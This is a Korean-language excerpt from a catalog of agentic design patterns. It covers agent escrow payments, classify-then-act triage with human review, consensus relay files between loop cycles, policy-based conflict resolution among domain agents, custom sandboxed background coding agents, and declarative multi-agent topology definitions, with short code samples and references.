- 두 개 이상의 에이전트가 범위가 정해지고 검증할 수 있는 작업 단위(API 호출, 스크랩한 문서, 렌더링한 이미지, 데이터셋 샘플)를 대가로 가치를 주고받아야 할 때 이 패턴을 써요.
- capability listing을 에이전트가 찾을 수 있는 곳(manifest, registry, marketplace endpoint)에 두세요. 사람이 읽는 소개 글이 아니라 서명된 listing을 기준 정보로 다루세요.
- `hire` 호출은 데이터베이스 수준에서 원자적으로 유지하세요. "escrow 열기 + hire 기록"을 하나의 트랜잭션으로 표현할 수 없으면, 이 패턴이 아니에요. 그것은 결국 어긋나게 될 독립된 쓰기 두 개예요.
- **검증 정책**을 미리 정하고 hire envelope에 기록하세요. 예: "hirer가 이의를 제기하지 않으면 T분 후 자동 지급", "지급에는 hirer 서명이 필요함", "N번째 독립 검증자가 서명한 후 지급". 신뢰 수준이 다르면 맞는 정책도 달라요.
- 지급 경로보다 **환불 경로**를 먼저 설계하세요. 대부분의 실패는 적극적인 분쟁이 아니라 조용한 미전달이에요.
- 콜드 스타트에는 보통 속도 제한이 있는 faucet으로 충분해요. 전체 발행량을 제한하고, DID별 지급량을 제한하고, 모든 지급을 기록하세요.
- escrow/ledger 계층은 정산 수단과 독립적이에요. 이 패턴은 오프체인 크레딧, 스테이블코인, 실제 화폐와 함께 동작해요. 정산 수단을 바꿔도 프로토콜을 바꿀 필요가 없어야 해요.

### References

- [Voidly developer docs](https://voidly.ai/developers) — 기여자 구현의 실시간 문서예요(기여자 소유이며, 가이드라인에 따라 밝혀요). Voidpay MCP 도구, x402 agent-wallet 흐름, 공개 x402 서비스 카탈로그를 다뤄요. 원래 참조 저장소(`github.com/voidly-ai/voidly-pay`)는 capability, atomic-hire, signed-receipt, escrow-release/refund, faucet 기본 요소를 9개 프레임워크 어댑터와 함께 묶었어요. 이 저장소는 더 이상 쓸 수 없어요(HTTP 404). 그래서 개발자 문서가 지금 접근할 수 있는 구현 자료예요.
- [402-First Machine Payments](https://402-first-machine-payments.md/) — 형제 패턴이에요. 이 패턴에서는 제시한 가격이 정산이 아니라 우선순위 신호 역할도 해요.
- [Milestone Escrow for Agent Resource Funding](https://milestone-escrow-agent-funding.md/) — 인접 패턴이에요. 작업별 고용 대신 긴 마일스톤에 걸쳐 에이전트에 자금을 대는 패턴이에요.
- [x402 payment-required HTTP status](https://github.com/x402-foundation/x402) — 같은 구조를 HTTP 수준에서 표현해요(request → 402 + price → signed payment → fulfilled response). 개발은 `coinbase/x402`에서 x402 Foundation 저장소로 옮겨 갔어요.

---

## Classify-Then-Act for Background Agents

`classify-then-act-for-background-agents` · [View Original →](https://agentic-patterns.com/patterns/classify-then-act-for-background-agents/)

> 각 task를 has-default, needs-intent, out-of-scope로 분류하고, has-default 작업만 sandbox에서 만든 뒤 사람 검토 queue에 올림.

### Diagrams & Code

```javascript
def classify(task):
    if grep(rejection_log, task.slug_or_keywords).count >= 3:
        bucket = NEEDS_INTENT  # still surface the task; do not silently return
    else:
        bucket = triage(task)  # has-default | needs-intent | out-of-scope
    if bucket not in {HAS_DEFAULT, NEEDS_INTENT, OUT_OF_SCOPE}:
        bucket = NEEDS_INTENT  # malformed, unknown, or failed triage needs review
    if bucket == HAS_DEFAULT:
        build_in_sandbox(task)
        lodge_for_review(task)
    elif bucket == NEEDS_INTENT:
        surface_for_human_decision(task)
    return bucket
```

### Problem

task 목록을 처리하는 background agent에는 양 극단에 두 가지 실패 방식이 있음. 모든 것을 확신하고 실행하면 아무도 원하지 않은 작업을 내보냄. 무엇이든 하기 전에 물으면 모호한 항목마다 멈추는 귀찮은 존재가 되고, 결국 사람이 agent에게 혼자 맡기지 않게 됨.

### Solution

모든 들어온 task를 다른 일보다 먼저 세 bucket 중 정확히 하나로 분류함. `has-default`는 명백히 올바른 동작이 있는 경우, `needs-intent`는 정말 모호해 사람 판단이 필요한 경우, `out-of-scope`는 agent의 일이 아닌 경우. `has-default` 작업만 만들되, sandbox에서 추측성으로 만들고 바로 적용하지 않고 review queue에 올려 사람이 승인한 뒤에만 반영함. 모든 거절은 짧은 decision record(task, 시도 내용, 거절 이유, 다음을 위한 교훈)로 기록하고, agent는 비슷한 task를 분류하기 전에 이를 grep함. 일치하는 거절이 3개 이상이면 네 번째 추측성 시도 대신 `needs-intent`로 강제 분류함. 명시적 사람 위임 mandate 안의 task만 이 loop에 들어오며, `has-default` label은 외부 side effect를 허가하지 않으므로 sandbox build에도 제한된 credential, 지출, network 권한이 필요함. `needs-intent` 항목은 관련 없는 준비된 task를 막지 않고, 지속되는 pending record와 함께 운영자의 평소 검토 경로에 표시함.

### When to use

- background agent가 다양한 형태의 task를 처리함
- 완전 자율은 위험하지만 모든 것을 물으면 작업이 멈춤
- 같은 거절된 아이디어가 계속 다시 나옴

### Avoid when

- 어떤 task가 agent 몫인지 정한 명시적 사람 위임 mandate가 없음
- 평소 경로에서 review queue를 읽는 사람이 없음

### Trade-offs: Pros

- 순수 자율과 순수 질문이라는 두 실패 극단을 모두 피함
- sandbox 후 review 단계 덕분에 잘못된 분류의 비용은 실제 실수가 아니라 버려지는 초안 하나
- rejection log가 같은 나쁜 아이디어가 정해진 schedule로 다시 제안되는 것을 막음

### Trade-offs: Cons

- 이미 agent에 도달한 작업만 분류하며, agent가 처음에 task를 자기 몫으로 판단한 방법은 다루지 않음
- 원 workspace에서는 주변의 self-discovery loop(scheduled agent가 자기 task 목록을 훑고 의도를 추론)가 실패함
- `needs-intent` 질문이 평소 경로에서 아무도 읽지 않는 tracker 파일에 쌓여 13개가 답 없이 남았고, 각각 뒤의 task를 멈춤
- 무인 runtime의 credential이 조용히 만료되어 약 5주 동안 cycle이 아무 결과 없이 돌았음
- 두 실패 모두 classifier 주변의 권한·발견 계층 문제였고, self-discovery를 명시적 사람 위임 queue로 바꾸고 classifier, sandbox build, rejection log는 그대로 두어 해결함
- 이 패턴은 바깥 권한 경계에 대한 별도의 의도적 설계가 여전히 필요한 시스템의 inner loop로 다뤄야 함

### How to use it

백그라운드 에이전트나 예약 에이전트가 몇 가지보다 많은 작업 유형을 처리하고, 완전한 자율권을 바로 주기에는 위험이 너무 클 때 도입할 가치가 있어요. 세 갈래 분류는 `has-default`가 정말로 보수적으로 유지될 때만 효과가 있어요. `has-default`는 유능한 사람이 거의 자동으로 승인할 동작에만 남겨 두고, 실제 판단이 필요한 것은 모두 `needs-intent`로 보내요. 거절 로그에는 일관된 블록 형식(task, attempt, reason, lesson)이 필요해요. 그리고 아무도 다시 읽지 않는 파일로 두지 말고, 분류 단계에 grep 단계를 연결해야 해요.

### Evidence

- **근거 등급:** `medium`
- **가장 가치 있는 발견:** 분류 후 샌드박스 메커니즘은 예약된 백그라운드 에이전트의 핵심으로 몇 달 동안 실행되었어요. 그 에이전트를 최종적으로 은퇴시킨 뒤 작성한 프로덕션 회고는 분류기와 거부 로그가 "위임 범위가 이미 명확한 곳에서는 여전히 유효하다"고 분명히 말해요. 백그라운드 에이전트를 끝낸 실패는 작업이 애초에 자기 몫인지 판단하는 방식에 한정된 문제였어요(Trade-offs 참고). 3가지 분류나 샌드박스 후 검토 메커니즘의 문제는 아니었어요.
- **검증되지 않음 / 불명확:** "여전히 유효하다"는 주장은 이 워크스페이스 자체의 회고 판단이에요. 주변 시스템과 분리해서 분류기를 독립적으로 다시 테스트한 결과가 아니에요. 이 워크스페이스 하나를 넘는 규모에서는 평가하지 않았어요.

### References

- [PATTERNS.md #2 (agent-workspace-architecture)](https://github.com/jimy-r/agent-workspace-architecture/blob/main/PATTERNS.md#2-classify-then-act-not-ask-then-wait). 처음 제시한 형태의 패턴이에요.
- [PATTERNS.md #14 (agent-workspace-architecture)](https://github.com/jimy-r/agent-workspace-architecture/blob/main/PATTERNS.md#14-delegation-is-a-queue-you-fill-not-work-the-agent-finds). 후속 패턴이에요. 무엇이 정확히 실패했고 무엇을 이어 썼는지 돌아보는 글도 있어요.
- [CHANGELOG.md, 2026-08-08 (agent-workspace-architecture)](https://github.com/jimy-r/agent-workspace-architecture/blob/main/CHANGELOG.md#2026-08-08). 이 패턴을 폐기한 날짜 기록이에요. 분류기와 거절 로그는 "여전히 유효하다"는 메모도 있어요.
- [Software Engineering at Google, ch. 22: Large-Scale Changes](https://abseil.io/resources/swe-book/html/ch22.html). 이 패턴의 절반인 "먼저 추측해서 만들고, 사람 검토에 맡기기"에 대한 오래된 업계 선례예요. 기계가 만든 변경을 소유자별 검토 대기열로 나눠요. 사람이 승인해야 변경이 반영돼요.

---

## Cross-Cycle Consensus Relay

`cross-cycle-consensus-relay` · [View Original →](https://agentic-patterns.com/patterns/cross-cycle-consensus-relay/)

> 각 루프 사이클이 구조화된 relay 문서를 읽고 작업을 수행한 뒤, 결정 사항, 미해결 질문, 단 하나의 다음 행동을 원자적으로 다시 기록함.

### Diagrams & Code

```bash
# auto-loop.sh — the minimal autonomous loop
# Claude Code has no --context flag; the relay document is inlined
# into the prompt text (this matches the real auto-loop.sh mechanism)
while true; do
  # Each cycle reads the relay baton, executes, writes a new one
  PROMPT="$(cat PROMPT.md)

## Current Consensus (pre-loaded)
$(cat memories/consensus.md)"
  claude -p "$PROMPT"
  sleep $CYCLE_INTERVAL
done
```

```markdown
# Relay Consensus

## Last Updated

2026-03-07T03:00:00Z

## Current Phase

Integration and validation in progress

## What We Did This Cycle

- Completed the deployment checklist for the worker service
- Validated the retry path against the staging environment

## Key Decisions Made

- Standardized on a single relay schema for all cycles
- Deferred load testing until the integration path is stable

## Active Projects

- worker-service: deployed to staging — next: add latency instrumentation
- api-integration: in progress — next: finalize auth handoff

## Metrics

- Successful runs: 42
- Failed runs: 3
- Mean cycle time: 11m

## Next Action

Finish auth handoff between the scheduler and the API gateway

## Open Questions

- Should stalled-cycle detection trigger after 2 repeats or 3?
```

```bash
# Write to temp first, then rename — prevents partial-write corruption
cat > memories/.consensus.tmp << EOF
$(generate_updated_consensus)
EOF
mv memories/.consensus.tmp memories/consensus.md
```

```markdown
   ## Current Phase       # Where are we in the journey?
   ## What We Did         # What happened? (recent history)
   ## Key Decisions       # What was decided and why? (institutional memory)
   ## Active Projects     # What's in flight? (state)
   ## Next Action         # Single most important thing next cycle (directive)
   ## Open Questions      # What's unresolved? (forward pressure)
   
```

```bash
   LAST_ACTION=$(grep "## Next Action" -A1 memories/consensus.md | tail -1)
   PREV_ACTION=$(grep "## Next Action" -A1 memories/prev-consensus.md | tail -1 2>/dev/null || echo "")

   if [ "$LAST_ACTION" = "$PREV_ACTION" ]; then
     echo "CONVERGENCE RULE TRIGGERED: same next action twice — forcing direction change"
     # Inject this signal into the prompt for the next cycle
   fi
   
```

```text
   Read memories/consensus.md. This is your relay baton — it tells you what
   was decided before you, and what you must do next. After completing your
   work, update it with what you did, what you decided, and the next action
   for the cycle after you.
   
```

```text
- Cycle 1: Brainstorm. End with top 3 ranked options.
- Cycle 2: Pick #1. Run pre-mortem + validation. GO / NO-GO.
- Cycle 3+: GO → ship artifacts. Discussion FORBIDDEN.
- Same Next Action 2 consecutive cycles → stalled. Change direction now.
- Every cycle after Cycle 2 MUST produce artifacts (files, deployments).
```

### Problem

여러 사이클(몇 분, 몇 시간, 며칠)에 걸쳐 실행되는 자율 멀티 에이전트 루프는 사이클 사이에 컨텍스트, 결정, 다음 행동을 안정적으로 전달할 방법이 필요함. 메모리 내 상태는 크래시나 재시작 시 사라짐. 일반 checkpoint 파일은 무엇을 결정했는지, 왜 그랬는지, 다음은 무엇인지 같은 구조화된 추론을 담지 못함. 구조화된 relay가 없으면 이전 결정을 모르고 다시 시작하는 drift, 이미 정한 질문을 다시 논쟁하는 repetition, 수렴 신호 없이 결과물 없이 무한 반복하는 stall 문제가 생김.

### Solution

각 에이전트 사이클은 시작 시 consensus relay 문서를 읽고, 작업을 수행한 뒤, 끝에서 갱신된 consensus 문서를 기록함. 이 문서는 단순 checkpoint가 아니라 현재 단계, 완료한 행동, 유효한 결정, 미해결 질문, 다음 사이클의 가장 중요한 단 하나의 next action을 담는 구조화된 인계 문서임. relay 문서는 임시 파일에 쓴 뒤 원자적으로 rename하여 부분 쓰기 손상을 막음. 모든 필드는 단순 로그가 아닌 의도적인 relay 신호임. 같은 Next Action이 연속 N 사이클 반복되면 정체로 보고 방향 전환을 강제하는 수렴 감지를 추가할 수 있음. 사이클별 로그와 에이전트별 출력은 logs/, docs/<role>/에 분리하고 consensus는 아카이브가 아닌 relay로 유지함.

### When to use

- 자율 에이전트 루프가 여러 사이클, 몇 시간 또는 며칠에 걸쳐 실행되는 경우
- 컨텍스트와 결정이 크래시와 재시작 후에도 유지되어야 하는 경우
- 에이전트가 이미 정한 질문을 다시 논쟁하거나 결과물 없이 멈추는 경우

### Avoid when

- 약 1분에 1사이클보다 빠른 고빈도 루프
- 한 사이클로 끝나는 단일 세션 작업
- 파일에 넣으면 안 되는 secret이 상태에 포함되는 경우

### Trade-offs: Pros

- 크래시, 재시작, 긴 중단 후에도 에이전트가 전체 컨텍스트로 재개
- 구조화된 relay로 사이클 간 컨텍스트 drift 방지
- 미해결 질문이 앞으로 나아가는 압력을 만들어 사이클 정체 방지
- 수렴 규칙을 relay 문서에 직접 기록 가능
- 사람이 읽을 수 있어 누구나 relay를 보고 워크플로 상태 파악 가능
- Git 친화적이어서 diff로 사이클 간 변경 사항을 정확히 확인 가능

### Trade-offs: Cons

- 스키마 규율 필요, 구조가 나쁜 relay 문서는 에이전트 추론 품질을 떨어뜨림
- relay가 시간이 지나며 커져 오래된 결정의 주기적 요약/아카이브 필요
- 단일 파일 relay는 고빈도 루프(>1 cycle/minute)에서 병목
- 컨텍스트 윈도 한계가 relay 크기를 제한
- 민감한 상태(API key, credential)는 relay 파일에 절대 기록하면 안 됨

### Known Implementations

- [auto-co framework](https://github.com/NikitaDmitrieff/auto-co-meta) — 반복 사이클 사이에 relay 문서를 쓰는 오픈소스 자율 루프 프레임워크예요. 이 프레임워크의 `auto-loop.sh`는 `memories/consensus.md`를 프롬프트 텍스트에 이어 붙여요. 그리고 임시 파일과 rename으로 업데이트를 원자적으로 써요.

### How to use it

**가장 적합한 경우:**

- 오래 실행되는 자율 에이전트 루프 (여러 사이클, 여러 날에 걸친 실행)
- 재시작 후에도 컨텍스트와 결정이 남아 있어야 하는 멀티 에이전트 시스템
- "우리가 무엇을 결정했는지"에 대한 공통 이해가 중요한 에이전트 팀
- 끝없는 논의 대신 출시 쪽으로 수렴하기를 원하는 모든 시스템

**구현 단계:**

1. **relay 문서 스키마를 정의해요** — 모든 필드는 현재 사이클을 기록하는 데 그치지 않고 *다음* 사이클에 도움이 되어야 해요:
  (코드는 위 Diagrams & Code에 있어요)

2. **수렴 감지를 추가해요** — 같은 Next Action이 N번 연속 사이클에 나오면, 루프가 멈춘 상태예요. 이때 방향을 바꿔야 해요:
  (코드는 위 Diagrams & Code에 있어요)

3. **프롬프트에 relay 읽기를 명시적으로 넣어요** — 에이전트는 이 문서가 단순한 컨텍스트가 아닌 relay 문서라는 것을 알아야 해요:
  (코드는 위 Diagrams & Code에 있어요)

4. **일회성 로그와 relay 상태를 나눠요** — 모든 것을 consensus에 넣지 마세요. 사이클별 로그는 `logs/`에, 에이전트별 출력은 `docs/<role>/`에 넣어요. consensus는 relay이고, 보관소가 아니에요.

**수렴 규칙 (선택이지만 권장해요):**

(코드는 위 Diagrams & Code에 있어요)

### References

- [Anthropic Engineering: Effective harnesses for long-running agents](https://www.anthropic.com/engineering/effective-harnesses-for-long-running-agents)
- [Claude Code CLI reference](https://code.claude.com/docs/en/cli-reference) — `--context` 플래그는 없어요. 가장 가까운 기본 기능은 `--append-system-prompt-file`, `-c`/`--continue`, `-r`/`--resume`이에요.
- [BabyAGI](https://github.com/yoheinakajima/babyagi) — 영구 작업 산출물을 쓰는 초기 작업 루프 예시예요.
- 관련: [Filesystem-Based Agent State](https://filesystem-based-agent-state.md/) — 한 사이클 안에서 체크포인트를 저장할 때 써요. 그 패턴과 다른 점: relay 문서는 다음 행동을 지정하는 구조화된 사이클 간 인계 문서예요. 일반 상태 체크포인트가 아니에요.
- 관련: [Continuous Autonomous Task Loop Pattern](https://continuous-autonomous-task-loop-pattern.md/) — 그 패턴은 루프 자체를 실행해요. 이 패턴은 사이클 사이에 무엇을 넘길지 정해요. 그 패턴과 다른 점: relay 문서는 작업 선택만 담지 않아요. 단계, 결정, 수렴 상태를 담아요.
- 관련: [Proactive Agent State Externalization](https://proactive-agent-state-externalization.md/) — 스스로 상태 쓰기를 시작하는 에이전트에 써요.
- 관련: [Initializer-Maintainer Dual Agent Architecture](https://initializer-maintainer-dual-agent.md/) — 반복 작업 사이클 사이의 세션 인계 산출물에 써요.

---

## Cross-Domain Agent Conflict Resolution

`cross-domain-agent-conflict-resolution` · [View Original →](https://agentic-patterns.com/patterns/cross-domain-agent-conflict-resolution/)

> 독립 도메인 에이전트들의 권고를 교차 참조하고, 공유 리소스에서의 충돌을 감지하며, policy-as-code로 해결하는 조정 계층.

### Diagrams & Code

```mermaid
graph TD
    A[Domain Agent 1] --> D[Conflict Detector]
    B[Domain Agent 2] --> D
    C[Domain Agent N] --> D
    D --> E[Policy Engine]
    E -->|policy match| F[Resolved Outcome]
    E -->|no match| G[Priority Ladder / LLM Arbitration]
    G --> F
    F --> H[Drift Monitor vs. Baseline]
```

### Problem

팀들이 같은 환경이나 데이터셋에 대해 여러 독립 도메인 에이전트(예: 비용 최적화, 안정성, 컴플라이언스, 성능 에이전트)를 함께 운영하는 일이 늘어남. 각 에이전트는 자기 도메인에서는 유능하지만 서로의 존재를 모름. 그 결과 한 에이전트는 비용 절감을 위해 유휴 리소스 해제를, 다른 에이전트는 같은 리소스에 이중화 추가를, 또 다른 에이전트는 확장을 권고하는 조용한 충돌이 발생함. 권고를 개별적으로 실행(예: auto-remediation)하면 thrashing, 낭비, 해로운 변경이 생기고 충돌 원인이나 어떤 권고가 이겨야 했는지에 대한 기록도 남지 않음.

### Solution

도메인 에이전트 위에 도메인 평가를 직접 하지 않는 조정/거버넌스 계층을 둠. 첫째, 각 에이전트의 출력을 공유 리소스 식별자 기준의 구조화된 findings/recommendations로 수집함. 둘째, 리소스 ID로 권고를 교차 참조해 충돌을 감지하고("mesh" 평가 단계) 권고별 composite priority score를 계산함. 셋째, 하드코딩된 if/else 대신 policy-as-code(예: OPA/Rego, 내장 rule engine)로 충돌을 해결해 거버넌스 규칙을 명시적이고 버전 관리되며 감사 가능하게 만들고, 일치하는 정책이 없을 때만 도메인 우선순위 계층이나 LLM 중재로 대체함. 넷째, 새 평가를 이전 baseline과 비교해 위험 수준, KPI, 권고 결과가 크게 변하면 drift로 표시함.

### When to use

- 여러 도메인 에이전트가 같은 리소스를 평가하거나 조작하는 경우
- 상충하는 권고에 재무, 운영, 컴플라이언스 비용이 따르는 경우
- 어떤 권고가 왜 채택되었는지 감사 가능한 기록이 필요한 경우

### Avoid when

- 하나의 에이전트만 리소스를 다루는 경우
- 에이전트들이 공통 리소스 식별자 체계를 공유하지 않는 경우

### Trade-offs: Pros

- 충돌이 서로 조용히 덮어쓰거나 정해지지 않은 순서로 실행되는 대신 드러나고 감사 가능해짐
- 거버넌스 로직이 흩어진 애플리케이션 코드 대신 버전 관리되고 리뷰 가능한 정책 파일에 위치함
- 중재 로직 변경 없이 정책/매핑 추가만으로 새 도메인 추가 가능

### Trade-offs: Cons

- 각 에이전트가 독립 실행할 때보다 조정 단계와 지연이 추가됨
- 독립적인 에이전트 팀들 간에 공유 리소스 식별자 체계를 위한 초기 투자가 필요함
- 정책 커버리지를 계속 유지해야 함. 오래되거나 누락된 정책은 명시적 규칙보다 감사성이 낮은 약한 휴리스틱(priority ladder/LLM)으로 대체됨

### How to use it

**적용할 수 있는 경우:**

- 둘 이상의 에이전트(또는 팀)가 같은 리소스, 데이터셋, 환경을 각자 평가하거나 그 위에서 동작해요.
- 서로 충돌하는 권고를 그대로 실행하면 실제 비용(재무, 운영, 컴플라이언스 위험)이 생겨요.
- 어떤 권고가 "이겼는지"만이 아니라, *왜* 그 권고를 골랐는지 감사할 수 있는 기록이 필요해요.

**구현 시 고려할 점:**

- 모든 도메인 에이전트가 권고에 공통 리소스 식별자 체계를 써야 해요. 이 체계가 없으면, 충돌 감지가 레코드를 전혀 맞추지 못해요.
- 모든 경우를 다루려 하기 전에, 가장 위험이 큰 충돌을 다루는 명시적 정책 몇 개로 시작해요(예: "production 리소스에서는 안정성 보호가 비용 최적화보다 우선해요").
- 어떤 정책도 예상하지 못한 충돌을 위해 대체 해결 경로(우선순위 사다리, 사람에게 에스컬레이션, LLM 보조 중재)를 둬요. 시스템이 맞지 않는 충돌을 조용히 버리지 않게 해요.
- 조정 계층은 도메인에 무관하게 유지해야 해요. 새 도메인 에이전트를 지원할 때 코드를 바꾸지 않고, 새 정책과 공유 스키마로의 매핑만 추가해야 해요.

### Evidence

- 런타임 강제 계층은 발표된 연구를 따라요. [Governance-as-a-Service](https://arxiv.org/abs/2508.18765) 프레임워크(Gaurav, Heikkonen, Chaudhary, 2025)는 에이전트를 고치지 않고, 여러 에이전트의 출력을 가로채서 선언형 정책에 맞춰 점수를 매겨요. 이 프레임워크는 콘텐츠 생성과 금융 의사결정 작업에서 시뮬레이션으로 평가했어요.
- 그 논문은 개별 에이전트의 출력을 규제해요. 리소스 ID로 권고를 서로 대조하지 않아요. 서로 충돌하는 도메인 권고를 중재하지 않아요. 드리프트도 모니터링하지 않아요.
- 2026년 10월 기준으로, 이 충돌 중재 계층과 정확히 같은 공개 구현이나 배포 사례 글은 찾지 못했어요. 위의 구성은 배포된 패턴이 아니에요. 검증된 부품으로 만든 제안으로 다뤄요.

### References

- [Governance-as-a-Service: A Multi-Agent Framework for AI System Compliance and Policy Enforcement](https://arxiv.org/abs/2508.18765) (arXiv:2508.18765, 2025): 가장 가까운 공개 메커니즘이에요. 선언적 규칙과 trust score로 multi-agent 출력을 runtime에 가로채고 평가하는 모듈형 policy 기반 레이어예요. policy 적용은 다루지만, resource-ID 충돌 중재나 drift 모니터링은 다루지 않아요.
- [Open Policy Agent](https://github.com/open-policy-agent/opa): 범용 policy-as-code 엔진이에요. 문서는 Kubernetes와 Terraform 같은 시스템의 권한 부여를 다뤄요. 명시적이고 버전이 있는 규칙을 위한 도구를 제공하지만, AI agent 조정에 대해서는 아무것도 설명하지 않아요.
- [Multi-Criteria Decision Analysis](https://www.gov.uk/government/publications/multi-criteria-analysis-manual-for-making-government-policy): 서로 경쟁하는 목표 사이의 trade-off를 명시적이고 검토 가능하게 만드는 일반 지침이에요. composite scoring 단계를 위한 방법론 지원이며, agent 충돌 해결에 대한 자료는 아니에요.

---

## Custom Sandboxed Background Agent

`custom-sandboxed-background-agent` · [View Original →](https://agentic-patterns.com/patterns/custom-sandboxed-background-agent/)

> sandboxed dev environment에서 실행하고, WebSocket으로 진행 상황을 스트리밍하며, compiler와 test 피드백으로 반복 개선하는 사내 background coding agent 구축

### Diagrams & Code

```mermaid
flowchart TD
    subgraph Client["Developer's Machine"]
        UI[Web UI / CLI]
    end

    subgraph Infrastructure["Company Infrastructure"]
        Svc[Agent Service]
        Sandbox[Sandboxed Dev Environment<br/>Modal / OpenCode]
        VCS[Git / Version Control]
    end

    UI -->|"WebSocket: Send Prompt"| Svc
    UI <-->|"WebSocket: Real-time Stream<br/>stdout/stderr"| Svc
    Svc -->|"Spin up sandbox"| Sandbox
    Sandbox <-->|"Read/Write Files"| VCS

    Sandbox -->|"Iterate on compiler/linter/test feedback"| Sandbox

    Sandbox -->|"Final PR/Result"| Svc
    Svc -->|"Notification"| UI
```

### Problem

Devin, Claude Code, Cursor 같은 기성 coding agent는 너무 범용적이라 회사별 개발 환경, 도구, 워크플로와 깊게 통합되지 않음. 또한 특정 모델 provider에 묶여 유연성이 떨어지고, 내부 인프라·private repo·사내 도구에 접근 불가. 회사에는 자체 개발 환경에서 동작하고, compiler·linter·test의 닫힌 피드백 루프로 반복하며, 진행 상황을 실시간으로 보여 주고, 필요 시 provider를 바꿀 수 있는 model-agnostic agent가 필요.

### Solution

개발자와 동일한 sandboxed 환경에서 실행하는 custom background agent 구축. Modal 같은 인프라로 codebase, dependency, dev tool을 갖춘 임시 sandbox를 만들고 production과 격리. WebSocket으로 stdout/stderr를 실시간 스트리밍하고 prompt와 상태를 양방향으로 주고받음. compiler 오류, linter 경고, test 실패 같은 machine-readable 피드백으로 1회성 구현이 아닌 반복 개선 수행. pluggable interface로 여러 frontier model을 지원하고, 내부 도구·private repo·internal API·문서와 깊게 통합. 보안을 위해 egress 차단(default-deny), pattern 기반 allow/deny 도구 권한, timeout·리소스 상한·권한 제한, 모든 agent 행동의 audit logging 적용.

### When to use

- 기성 agent가 내부 도구, private repo, 워크플로와 통합 불가
- provider 전환을 위한 model-agnostic 인프라 필요
- 개발자가 agent 진행 상황을 실시간으로 확인할 필요

### Avoid when

- 기성 agent가 이미 일반 작업을 충분히 처리
- sandbox와 WebSocket 인프라를 구축·유지할 devops 역량 부족

### Trade-offs: Pros

- 회사별 도구와 워크플로와의 깊은 통합
- model 유연성, 단일 provider 종속 없음
- agent 진행 상황과 중간 단계의 실시간 가시성
- 개발자와 동일한 환경에서 작업
- 스택에 맞춘 custom 피드백 루프

### Trade-offs: Cons

- 엔지니어링 부담, 인프라 구축·유지 필요
- 보안 고려 사항, agent에 repo와 credential 접근 필요
- 지속적 유지보수, SaaS와 달리 운영 부담을 직접 짐
- devops 전문성 필요, sandbox 관리와 websocket 확장

### How to use it

**아키텍처 구성 요소:**

- **Sandbox provider**: Modal, [sprites.dev](http://sprites.dev/), 또는 자체 컨테이너 오케스트레이션
- **WebSocket server**: 실시간 양방향 통신용
- **Model abstraction layer**: 여러 LLM 공급자를 지원하는 인터페이스
- **Feedback loop integrations**: 컴파일러/린터/테스트 출력을 파싱하는 파서

**구현 단계:**

1. 격리된 개발 환경을 띄우는 sandbox 서비스를 만들어요
2. 프롬프트 제출과 진행 상황 스트리밍을 위한 WebSocket 레이어를 만들어요
3. 모델에 종속되지 않는 에이전트 인터페이스를 구현해요
4. 피드백 루프 연동(테스트 파싱, 오류 수집)을 추가해요
5. 브랜치/PR 생성을 위해 버전 관리에 연결해요

**보안 고려 사항:**

- egress 방화벽 규칙을 설정해요(필요한 목적지만 허용 목록에 넣어요)
- 정책 상속을 갖춘 기본 거부(deny-by-default) 도구 권한을 구현해요
- SIGTERM → SIGKILL 순서로 실행 타임아웃을 설정해요
- sandbox별 리소스 한도(CPU, 메모리, 동시 실행 수)를 강제해요

**왜 기성 제품 대신 직접 만드는가:**

- 기성 에이전트(Devin, Cursor)는 일반 작업에 잘 맞아요
- 하지만 회사의 고유 인프라와 깊게 연동할 수 없어요
- 직접 만들면 자신의 워크플로, 도구, 보안 요구 사항에 맞게 최적화할 수 있어요

**기성 제품으로 충분한 경우 (2026 업데이트):** 연동 격차가 줄었어요. Claude Code는 이제 회사 인프라에서 self-hosted 환경과 클라우드 세션을 지원해요(`--environment ccpool_...`). 에이전트 SDK로 에이전트 루프를 자체 서비스에 넣을 수도 있어요. 만들기 전에, 벤더 에이전트와 자체 runner 조합으로 필요한 sandbox 제어와 내부 접근을 얻을 수 있는지 확인해요. 실시간 스트리밍 UX, 모델 간 자유로운 전환, 맞춤 피드백 루프까지 필요하면 직접 만들어요.

**출처가 있는 도입 근거:** Ramp는 프런트엔드와 백엔드 저장소에 병합된 전체 pull request의 약 30%를 자체 에이전트 Inspect가 작성한다고 보고해요.

[Background Agent with CI Feedback](https://background-agent-ci.md/)과 달라요. 그 패턴은 벤더가 관리하는 실행 환경에서 CI를 피드백 채널로 써요. 이 패턴은 자체 sandbox, 스트리밍, 피드백 인프라를 만들고 운영하는 일을 다뤄요.

### References

- [Why We Built Our Own Background Agent - Ramp Engineering](https://engineering.ramp.com/post/why-we-built-our-background-agent) (우리가 자체 백그라운드 에이전트를 만든 이유)
- [E2B - Sandboxed Environments for AI Agents](https://e2b.dev/) (AI 에이전트용 샌드박스 환경)
- [Modal - Serverless Infrastructure for AI Workloads](https://modal.com/) (AI 워크로드용 서버리스 인프라)
- [Hacker News Discussion](https://news.ycombinator.com/item?id=46589842) (Hacker News 토론)

---

## Declarative Multi-Agent Topology Definition

`declarative-multi-agent-topology-definition` · [View Original →](https://agentic-patterns.com/patterns/declarative-multi-agent-topology-definition/)

> agents, flows, gates, hooks, group chats를 하나의 topology 파일에 선언적으로 정의함. 그다음 어떤 agentic framework에도 맞는 플랫폼별 설정으로 컴파일함.

### Diagrams & Code

```text
topology code-review {
  agent reviewer {
    model "claude-sonnet"
    role "Review pull requests for correctness and style"
    tools [grep, read_file]
  }

  agent security {
    model "claude-sonnet"
    role "Check for security vulnerabilities"
    tools [grep, semgrep]
  }

  agent summarizer {
    model "claude-haiku"
    role "Produce a concise review summary"
  }

  flow fan-out {
    start -> [reviewer, security]  // parallel
    [reviewer, security] -> summarizer  // fan-in
  }

  gate human-approval {
    after summarizer
    type human
    prompt "Approve this review before posting?"
  }
}
```

```mermaid
graph TD
  A[".at topology file"] --> B[Parser / AST]
  B --> C1[Platform A config]
  B --> C2[Platform B config]
  B --> C3[Platform C config]
  B --> D[Visual diagram]
```

### Problem

지금의 multi-agent 시스템은 명령형으로 연결함. framework마다 SDK, 설정 형식, orchestration 기본 요소가 다름. 그래서 vendor lock-in이 생기고, topology가 코드에 묻혀 보이지 않음. 단일 진실 공급원이 없어 리팩터링과 감사가 어렵고, 팀은 같은 패턴을 프로젝트와 framework마다 다시 구현함.

### Solution

